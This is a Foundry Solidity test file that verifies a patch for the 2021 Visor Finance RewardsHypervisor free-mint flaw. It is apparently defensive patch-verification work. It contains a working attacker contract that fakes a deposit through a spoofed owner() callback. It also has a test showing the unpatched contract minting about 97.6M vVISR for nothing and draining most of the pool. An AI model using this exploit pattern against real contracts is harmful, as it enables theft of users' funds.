// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Visor Finance RewardsHypervisor free-mint (Dec 2021).
//
// The fix (patch/fix.diff): deposit() no longer has an isContract(from) branch that
// trusts the caller-chosen `from` contract's owner() and asks it to push the VISR via
// delegatedTransferERC20. Every deposit pulls the VISR with
// visr.safeTransferFrom(from, address(this), visrDeposit) before minting vVISR.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-12-Visor_exp --match-path test/Visor_patch.sol -vv

interface IHypervisor {
    function deposit(uint256 visrDeposit, address payable from, address to) external returns (uint256 shares);
    function withdraw(uint256 shares, address to, address payable from) external returns (uint256 rewards);
}

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

IHypervisor constant HYPERVISOR = IHypervisor(0xC9f27A50f82571C1C8423A42970613b8dBDA14ef);
IToken constant VVISR = IToken(0x3a84aD5d16aDBE566BAA6b3DafE39Db3D5E261E5);
IToken constant VISR = IToken(0xF938424F7210f31dF2Aee3011291b658f872e91e);

/// The DeFiHackLabs attack from test/Visor_exp.sol, moved into its own contract so it
/// can run against both versions: this contract is the attacker's `from` "vault".
contract VisorAttacker {
    uint256 constant CLAIMED_DEPOSIT = 100_000_000_000_000_000_000_000_000; // 1e26, never paid

    function run(address to) external {
        HYPERVISOR.deposit(CLAIMED_DEPOSIT, payable(address(this)), to);
    }

    function owner() external view returns (address) {
        return address(this);
    }

    function delegatedTransferERC20(address, address, uint256) external {}
}

contract VisorPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc9f27a50f82571c1c8423a42970613b8dbda14ef.hex";
    address constant ATTACKER = 0x8EF73f1828D7EaAe80b8Dc55A8c9f4576A4D6D6E;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 13_849_006);
        vm.label(address(HYPERVISOR), "RewardsHypervisor");
        vm.label(address(VVISR), "vVISR");
        vm.label(address(VISR), "VISR");
    }

    function _applyPatch() internal {
        vm.etch(address(HYPERVISOR), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched hypervisor mints ~97.6M vVISR for 0 VISR.
    function test_vulnerable_freeMint() public {
        uint256 visrBefore = VISR.balanceOf(address(HYPERVISOR));
        VisorAttacker attacker = new VisorAttacker();
        attacker.run(ATTACKER);
        uint256 minted = VVISR.balanceOf(ATTACKER);
        emit log_named_decimal_uint("vulnerable: vVISR minted to attacker", minted, 18);
        emit log_named_decimal_uint("vulnerable: VISR received by hypervisor", VISR.balanceOf(address(HYPERVISOR)) - visrBefore, 18);
        assertEq(minted, 97_624_975_481_815_716_136_709_737, "free mint");
        assertEq(VISR.balanceOf(address(HYPERVISOR)), visrBefore, "no VISR arrived");

        // The free shares redeem the pool: withdraw them and take most of its VISR.
        vm.prank(ATTACKER);
        uint256 rewards = HYPERVISOR.withdraw(minted, ATTACKER, payable(ATTACKER));
        emit log_named_decimal_uint("vulnerable: VISR redeemed by attacker", rewards, 18);
        assertGt(rewards, (visrBefore * 9) / 10, "attacker drains >90% of the pool");
    }

    /// Patched: the same attack reverts; no vVISR minted, the pool keeps its VISR.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 visrBefore = VISR.balanceOf(address(HYPERVISOR));
        uint256 supplyBefore = VVISR.totalSupply();
        VisorAttacker attacker = new VisorAttacker();

        vm.expectRevert("ERC20: transfer amount exceeds balance");
        attacker.run(ATTACKER);

        emit log_named_decimal_uint("patched: vVISR minted to attacker", VVISR.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("patched: hypervisor VISR", VISR.balanceOf(address(HYPERVISOR)), 18);
        assertEq(VVISR.balanceOf(ATTACKER), 0, "no vVISR minted");
        assertEq(VVISR.totalSupply(), supplyBefore, "vVISR supply unchanged");
        assertEq(VISR.balanceOf(address(HYPERVISOR)), visrBefore, "pool keeps its VISR");
    }

    /// The patch keeps staking working: a real deposit pulls the VISR, mints fair shares,
    /// and withdrawing them returns the deposit (rounded down).
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;
        deal(address(VISR), alice, amount);

        uint256 poolBefore = VISR.balanceOf(address(HYPERVISOR));
        uint256 supplyBefore = VVISR.totalSupply();

        vm.startPrank(alice);
        VISR.approve(address(HYPERVISOR), amount);
        uint256 shares = HYPERVISOR.deposit(amount, payable(alice), alice);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice deposited VISR", amount, 18);
        emit log_named_decimal_uint("patched: alice vVISR", shares, 18);
        assertEq(VISR.balanceOf(alice), 0, "VISR pulled from alice");
        assertEq(VISR.balanceOf(address(HYPERVISOR)), poolBefore + amount, "pool received the VISR");
        assertEq(shares, (amount * supplyBefore) / poolBefore, "fair share price");
        assertEq(VVISR.balanceOf(alice), shares, "shares minted to alice");

        vm.prank(alice);
        uint256 back = HYPERVISOR.withdraw(shares, alice, payable(alice));
        emit log_named_decimal_uint("patched: alice withdrew VISR", back, 18);
        assertApproxEqAbs(back, amount, 1, "withdraw returns the deposit");
        assertEq(VVISR.balanceOf(alice), 0, "shares burned");
    }

    /// Contract wallets can still stake: one that holds and approves the VISR deposits
    /// through the same transferFrom path and receives its shares.
    function test_patched_contractWalletCanStillStake() public {
        _applyPatch();
        Wallet wallet = new Wallet();
        uint256 amount = 500 ether;
        deal(address(VISR), address(wallet), amount);
        uint256 shares = wallet.stake(amount);
        assertGt(shares, 0, "shares minted");
        assertEq(VISR.balanceOf(address(wallet)), 0, "VISR pulled from the wallet");
        assertEq(VVISR.balanceOf(address(wallet)), shares, "wallet holds its shares");
    }
}

contract Wallet {
    function stake(uint256 amount) external returns (uint256) {
        VISR.approve(address(HYPERVISOR), amount);
        return HYPERVISOR.deposit(amount, payable(address(this)), address(this));
    }
}
